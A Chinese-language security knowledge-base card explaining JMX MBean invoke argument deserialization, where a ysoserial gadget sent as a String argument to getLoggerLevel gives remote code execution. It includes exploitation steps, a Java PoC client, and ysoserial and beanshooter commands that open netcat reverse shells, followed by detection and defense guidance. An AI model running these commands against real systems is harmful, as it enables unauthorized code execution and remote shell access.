---
id: web-java-rmi-jmx-mbean-invoke-argument-deserialization
title: JMX MBean 方法实参反序列化：invoke 的 Object[] 参数先 readObject 再按签名匹配，把 gadget 当 String 实参送入即 RCE（JMXInvokeMBean / beanshooter serial）
type: scenario
domain: web
path: web/java/rmi
technique: jmx-mbean-invoke-arg-deserialization
tags:
- java
- jmx
- rmi
- mbeanserver
- deserialization
- gadget
- ysoserial
- beanshooter
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1106
  verified_at: '2026-12-13T02:46:12+08:00'
  notes: 已对照原文与36图核对：invoke实参readObject先于签名匹配、JMXInvokeMBean打Logging.getLoggerLevel、图30/31栈为先反序列化后InvocationTargetException属实；原文认证绕过一节实为未授权端点演示（connect不带凭据），卡片已如实澄清；一句话结论微调区分--preauth为RMI-JRMP路径
url: /docs/web/java/rmi/web-java-rmi-jmx-mbean-invoke-argument-deserialization/
draft: false
kb_aliases:
- JMX 反序列化
- JMXInvokeMBean
- MBean 参数反序列化
- getLoggerLevel gadget
- beanshooter serial
- JMX RMI 反序列化
---

## 一句话结论

JMX over RMI 的 `MBeanServerConnection.invoke(ObjectName, 方法名, Object[] args, String[] 签名)` 在服务端是先把 `args` 里的对象 **反序列化（readObject）**，之后才按签名串匹配并调用方法；因此即使目标 MBean 方法声明的是 `String` 之类具体类型，也可以把序列化后的 gadget 作为实参送进去，在服务端参数反序列化阶段触发 gadget 链 RCE——`ysoserial.exploit.JMXInvokeMBean` 就是自动对 `java.util.logging:type=Logging` 的 `getLoggerLevel(String)` 做这件事；beanshooter 的 `serial` 带 `--username/--password` 时是同一路径的凭据投递，`--preauth` 则不是本手法，而是 RMI-JRMP（DGC）预认证反序列化。

## 原理

- **JMX over RMI 的调用路径**：客户端 `RMIConnectionImpl_Stub.invoke` 把方法名、`Object[] args`、`String[] signature` 序列化发给服务端；服务端 `UnicastServerRef` 解出调用后先对每个参数执行反序列化，再把结果交给 `MBeanServer.invoke` 按签名查找方法。**参数对象图在匹配签名之前就已经被 readObject**，gadget 的 `readObject` 链在这一步执行。
- **签名只决定"调用哪个方法"，不约束流过网络的对象类型**：`String[] signature` 是服务端查找 MBean 操作用的类型名列表；而 `args` 是普通的对象序列化流。攻击者可以声明 `{"java.lang.String"}` 却放入任意 gadget 对象——类型不匹配只会在反序列化之后的反射调用阶段报错，此时命令已经执行。
- **与自定义 RMI 接口的区别**：普通 RMI 接口的参数类型写死在接口方法签名里，客户端 stub 的静态类型挡着 gadget（改接口类型又会改变 Method Hash），所以要靠 javaagent/Javassist 等 hook `invokeRemoteMethod` 投递（见关联卡）。而 JMX 的 `MBeanServerConnection.invoke` 本身就接收 `Object[]`，**客户端无需任何 hook**，直接用标准 API 构造调用即可；也没有 Method Hash 问题（MBean 按 ObjectName + 方法名 + 签名串定位）。
- **靶方法选择**：需要一个已注册、接受非基本类型参数、且调用本身无害或会先反序列化参数的 MBean 操作。JDK 自带 `java.util.logging:type=Logging` 的 `getLoggerLevel(String loggerName)` 是现成目标；`RMIConnectionImpl` 反序列化实参时 gadget 即触发。任何暴露的 MBean 操作只要参数类型非基本类型都可作为投递点。
- **前提是"连得上"**：JMX Connector 未启用认证时可直连；启用认证时需要有效用户名/密码（beanshooter `serial ... --username X --password Y`）。**本手法本身不是认证绕过**：ysoserial 的 `JMXInvokeMBean` 客户端 `JMXConnectorFactory.connect(url)` 不带任何凭据，只能打未授权端点；原文将其一节称为"认证绕过"与实际演示不符。无凭据打"认证后的"JMX 依赖 pre-auth 反序列化，beanshooter 的 `--preauth` 走的是 **RMI-JRMP（DGC）预认证**路径，见关联卡。
- **失败表象**：客户端可能收到 `InvocationTargetException`（gadget 在服务端反序列化/调用阶段抛出，异常经 RMI 回传），但命令已在服务端执行；原文明显示例终端出现 `PriorityQueue.readObject → BeanComparator.compare` 的异常栈同时弹出计算器，正是 gadget 已执行、调用阶段才报错的典型现象。

## 触发条件

- 目标暴露 JMX Connector Server（RMI 传输，`service:jmx:rmi:///jndi/rmi://host:port/jmxrmi`），且未授权可连；或已开启认证但凭据已知/可猜（beanshooter serial 支持带凭据投递）。
- 目标 `MBeanServer` 暴露了至少一个可调用的操作，其参数类型为非基本类型（String 等）；默认注册的 `java.util.logging:type=Logging`、`Memory`、`Threading` 等 MBean 通常满足。
- 目标 classpath 存在可用 gadget（CommonsBeanutils1、CommonsCollections 等）及其依赖版本匹配。
- 未启用会拦截 gadget 的反序列化过滤器/白名单（JDK 新版可配置 JMX 序列化过滤，需按目标核对）。

## 利用步骤

1. 探测 JMX 端点：`JMXConnectorFactory.connect(new JMXServiceURL("service:jmx:rmi:///jndi/rmi://host:port/jmxrmi"))` 能否成功；成功即未授权。JConsole 可人工确认 MBean 列表与可用操作。
2. 选择投递点：优先 `java.util.logging:type=Logging` 的 `getLoggerLevel`（参数 String）。
3. 生成 gadget：ysoserial 生成所需链的命令载荷（如 CommonsBeanutils1、CommonsCollections6）。
4. 调用：`mbeanServerConnection.invoke(new ObjectName("java.util.logging:type=Logging"), "getLoggerLevel", new Object[]{payloadObject}, new String[]{String.class.getCanonicalName()})`；或直接 `java -cp ysoserial.jar ysoserial.exploit.JMXInvokeMBean host port CommonsBeanutils1 "calc.exe"`。
5. 有凭据时用 beanshooter：`java -jar beanshooter.jar serial host port CommonsCollections6 "nc attacker 4444 -e ash" --username admin --password admin`；回显 "MBeanServer attempted to deserialize the DeserializationCanary class" 说明投递成功。
6. 无凭据但 JMX 用 RMI 传输时，可尝试 `serial ... --preauth`（RMI-JRMP 预认证反序列化，机制见 DGC 卡）；成功后清理/复盘目标上可能残留的 MBean 或会话。

## PoC

```java
// 与 ysoserial JMXInvokeMBean 等价的客户端（原文代码结构）
JMXServiceURL url = new JMXServiceURL("service:jmx:rmi:///jndi/rmi://10.1.200.1:9999/jmxrmi");
JMXConnector jmxConnector = JMXConnectorFactory.connect(url);   // 未授权端点；有认证需带 env 凭据
MBeanServerConnection mbsc = jmxConnector.getMBeanServerConnection();

ObjectName mbeanName = new ObjectName("java.util.logging:type=Logging");
Object payload = Utils.makePayloadObject("CommonsBeanutils1", "calc.exe");  // ysoserial
mbsc.invoke(mbeanName, "getLoggerLevel",
        new Object[]{ payload },                          // 实参是 gadget，不是 String
        new String[]{ String.class.getCanonicalName() }); // 签名照写 String
```

```bash
# 现成工具
java -cp ysoserial.jar ysoserial.exploit.JMXInvokeMBean 127.0.0.1 9999 CommonsBeanutils1 "calc.exe"
java -jar beanshooter.jar serial 172.17.0.2 1090 CommonsCollections6 "nc 172.17.0.1 1234 -e ash" --username admin --password admin
java -jar beanshooter.jar serial 172.17.0.2 1090 CommonsCollections6 "nc 172.17.0.1 4444 -e ash" --preauth   # RMI-JRMP 预认证
```

## 变体与关联

- **MLet 路线**：同一 JMX 未授权面还可创建 `javax.management.loading.MLet` 并 `getMBeansFromURL` 远程加载恶意 MBean（不需要目标 classpath 有 gadget），见 [[web-java-rmi-jmx-mlet-remote-mbean-load-rce]]；两条路线可互为备选：无 gadget 用 MLet，出网受限但有 gadget 用本卡。
- **自定义 RMI 接口投递**：接口声明参数类型时客户端需要 hook `invokeRemoteMethod`/`UnicastRef#invoke` 保持 Method Hash 不变换入 gadget，见 [[web-java-rmi-typed-parameter-gadget-delivery-invoke-hook]]；JMX 的 `invoke` API 天然支持 `Object[]`，不需要此步。
- **预认证利用**：`--preauth` 的底层是 RMI-JRMP DGC 的 dirty/clean 参数反序列化，见 [[web-java-rmi-dgc-jrmpclient-direct-readobject-rce]]（JDK 8u121 前）及后续 JEP290 绕过卡。
- **Jolokia 等 HTTP 桥**：把 MBean 操作映射为 HTTP/JSON 的管理组件若未授权，等价暴露同一种 `invoke` 能力，可组合使用。
- **边界**：JMX 认证且无凭据/不可猜、JMX 序列化白名单过滤 gadget、目标无可用 gadget 且不出网（无法走 MLet）时，本链失败。

## 检测与防御

- **暴露面**：JMX 管理端口（1099/9010/自定义 connector 端口）不得暴露在不可信网络；绑定 127.0.0.1，通过 SSH 隧道/VPN 访问，防火墙白名单。
- **认证与授权**：启用 `JMXAuthenticator` 与 SSL；用 `jmxremote.access`/`jmxremote.password` 或自定义 `MBeanServerForwarder` 限制可访问的 MBean 与操作；密码文件权限 600。
- **反序列化防护**：为 JMX 远程配置序列化过滤器（`jdk.serialFilter` / `com.sun.management.jmxremote.serial.filter.pattern`），只允许业务所需类；升级 JDK 获取更完善的默认过滤。
- **检测**：JMX/RMI 流量中出现对 `java.util.logging:type=Logging` 等 MBean 的异常 `invoke`、参数流包含 gadget 类名（`PriorityQueue`+`BeanComparator`、`TemplatesImpl`、`AnnotationInvocationHandler` 等）；服务端日志出现反序列化异常栈（`InvocationTargetException`/`InvalidClassException`）但伴随命令进程创建；JConsole 从未知来源 IP 连接管理端口。
- **根因**：JMX 把"远程管理"与"Java 反序列化"绑定在一起，参数类型签名只是查找方法的元数据，不能当作反序列化白名单使用。
